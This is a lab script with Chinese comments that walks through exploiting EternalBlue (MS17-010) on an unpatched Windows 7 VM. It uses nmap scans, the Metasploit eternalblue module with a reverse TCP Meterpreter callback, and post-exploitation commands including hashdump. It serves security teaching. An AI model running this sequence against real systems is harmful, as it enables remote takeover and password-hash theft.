#!/bin/bash
# =====================================================================
# 实验10：永恒之蓝（MS17-010 / CVE-2017-0144）漏洞利用实验
# 攻击机：Kali Linux 2026.3 （Nmap + Metasploit Framework）
# 靶机  ：Windows 7 SP1 x64 旗舰版（未打 MS17-010 补丁，防火墙关闭）
# 网络  ：VMware NAT（VMnet8，192.168.141.0/24），两机同一虚拟子网
#
# 用法说明：
#   - 标注 [靶机-Win7] 的命令在 Windows 7 命令提示符（cmd）中执行
#   - 标注 [攻击机-Kali] 的命令在 Kali 终端中执行
#   - 标注 [msfconsole] 的命令在 msfconsole 交互界面中逐条执行
#   - <靶机IP> / <Kali_IP> 请替换为实验时的实际地址
#   - 本脚本仅用于本人自建的隔离虚拟机环境，严禁用于未授权目标
# =====================================================================

# ---------------------------------------------------------------
# 第一部分：环境与连通性验证
# ---------------------------------------------------------------

# [靶机-Win7] 查看靶机本机 IP（记录 IPv4 地址，即 <靶机IP>）
ipconfig

# [靶机-Win7] 关闭防火墙（管理员 cmd 中执行；实验前提条件）
netsh advfirewall set allprofiles state off

# [靶机-Win7] 确认防火墙已全部关闭（三个配置文件均应显示 OFF）
netsh advfirewall show allprofiles state

# [攻击机-Kali] 查看 Kali 本机 IP（记录所选网卡的 IPv4，即 <Kali_IP>）
ip -4 addr show

# [攻击机-Kali] 测试与靶机的连通性（应收到回包，无丢失）
ping -c 4 <靶机IP>

# ---------------------------------------------------------------
# 第二部分：漏洞探测 —— 确认 445 端口开放与 MS17-010 存在
# ---------------------------------------------------------------

# [攻击机-Kali] 对靶机进行 TCP 端口扫描，确认 SMB 服务端口开放
#   -Pn       ：跳过主机发现（部分环境 ping 会被过滤，直接按主机在线处理）
#   -p 139,445：只扫描 NetBIOS/SMB 相关端口
#   -sV       ：探测端口上服务的版本信息
nmap -Pn -p 139,445 -sV <靶机IP>

# [攻击机-Kali] 调用 Nmap 官方 SMB 漏洞检测脚本验证 MS17-010
#   --script smb-vuln-ms17-010 ：使用 NSE 脚本发送特制 SMB 事务请求，
#   若目标存在永恒之蓝漏洞，输出中会出现 "VULNERABLE" 字样
nmap -p 445 --script smb-vuln-ms17-010 <靶机IP>

# ---------------------------------------------------------------
# 第三部分：MSF 漏洞利用 —— 加载永恒之蓝模块并配置参数
# ---------------------------------------------------------------

# [攻击机-Kali] 启动 Metasploit 控制台（-q 跳过启动横幅）
msfconsole -q

# ---- 以下命令均在 msfconsole 交互界面中执行 ----

# [msfconsole] 加载 MS17-010 辅助扫描模块，再次验证漏洞存在
#   auxiliary/scanner/smb/smb_ms17_010 通过 SMB 协议指纹判断
#   目标是否缺少 MS17-010 补丁（比 nmap 脚本更权威）
use auxiliary/scanner/smb/smb_ms17_010

# [msfconsole] 查看该模块可配置参数
show options

# [msfconsole] 设置扫描目标（RHOSTS 支持单个 IP、网段或列表文件）
set RHOSTS <靶机IP>

# [msfconsole] 执行扫描；输出 "The target is vulnerable"
#   即表明目标存在 MS17-010 漏洞，可进行利用
run

# [msfconsole] 在模块库中检索 MS17-010 相关模块
#   结果中包含辅助验证模块与利用模块，重点看
#   exploit/windows/smb/ms17_010_eternalblue（编号可代替完整路径使用）
search ms17-010

# [msfconsole] 切换到永恒之蓝利用模块
#   该模块利用 SMBv1 Trans2 请求处理中的内核缓冲区溢出，
#   在目标内核态执行载荷，直接获得 SYSTEM 最高权限会话
use exploit/windows/smb/ms17_010_eternalblue

# [msfconsole] 查看利用模块的全部参数、默认载荷与支持的目标平台
show options
show targets
show payloads

# [msfconsole] 设置目标主机（攻击对象）
set RHOSTS <靶机IP>

# [msfconsole] 设置回连地址（攻击机 Kali 自己的 IP，
#   Meterpreter 反弹 shell 将回连到这个地址）
set LHOST <Kali_IP>

# [msf-console] 设置回连端口（默认 4444，可保持不变）
set LPORT 4444

# [msfconsole] 确认攻击载荷：64 位反向 TCP Meterpreter
#   （Win7 x64 目标必须用 x64 载荷；模块默认已选好）
set payload windows/x64/meterpreter/reverse_tcp

# [msfconsole] 设置溢出后注入的系统进程名（默认 explorer.exe，较稳定）
set PROCESSNAME explorer.exe

# [msfconsole] 最终核对全部配置（重点检查 RHOSTS/LHOST 无误）
show options

# [msfconsole] 发起攻击！
#   成功时输出 "Meterpreter session 1 opened ..."，
#   提示符变为 meterpreter >，表示已控制靶机
#   （可加 -J 参数让会话驻留后台：exploit -J）
exploit

# ---------------------------------------------------------------
# 第四部分：会话验证与后渗透（选做）
# ---------------------------------------------------------------

# [msfconsole/meterpreter] 查看被控主机系统信息（主机名/系统版本/架构）
sysinfo

# [msfconsole/meterpreter] 查看当前权限（预期输出：NT AUTHORITY\SYSTEM，
#   说明已取得 Windows 内核级最高权限）
getuid

# [msfconsole/meterpreter] 查看注入的进程 PID 与进程列表
getpid
ps

# [msfconsole/meterpreter] 尝试进一步提升权限（通常已是 SYSTEM）
getsystem

# [msfconsole/meterpreter] 抓取目标屏幕截图（保存到 Kali 当前目录）
screenshot

# [msfconsole/meterpreter] 导出靶机本地用户的口令哈希（SAM 数据库）
#   仅限实验环境演示口令哈希可被离线破解的风险
hashdump

# [msfconsole/meterpreter] 进入靶机原生 cmd shell（exit 返回 meterpreter）
shell
whoami                       # 在靶机 shell 中确认当前用户为 SYSTEM
ipconfig                     # 查看靶机网络配置，确认控制的是目标主机
exit

# [msfconsole/meterpreter] 结束会话，完成实验
exit

# ---------------------------------------------------------------
# 第五部分：实验后记（写入报告的要点）
# ---------------------------------------------------------------
# 1. 攻击失败常见原因：靶机防火墙未关 / 已装 MS17-010 补丁 /
#    两机不在同一网段 / RHOSTS 或 LHOST 填错 —— 逐项核对 show options
# 2. 靶机蓝屏：内核态溢出本身不稳定所致，重启靶机后重试即可
# 3. 防御建议：及时安装 MS17-010 补丁、禁用 SMBv1、限制 445 端口
#    暴露面、开启防火墙与网络分段、部署 IDS 与日志审计
# =====================================================================
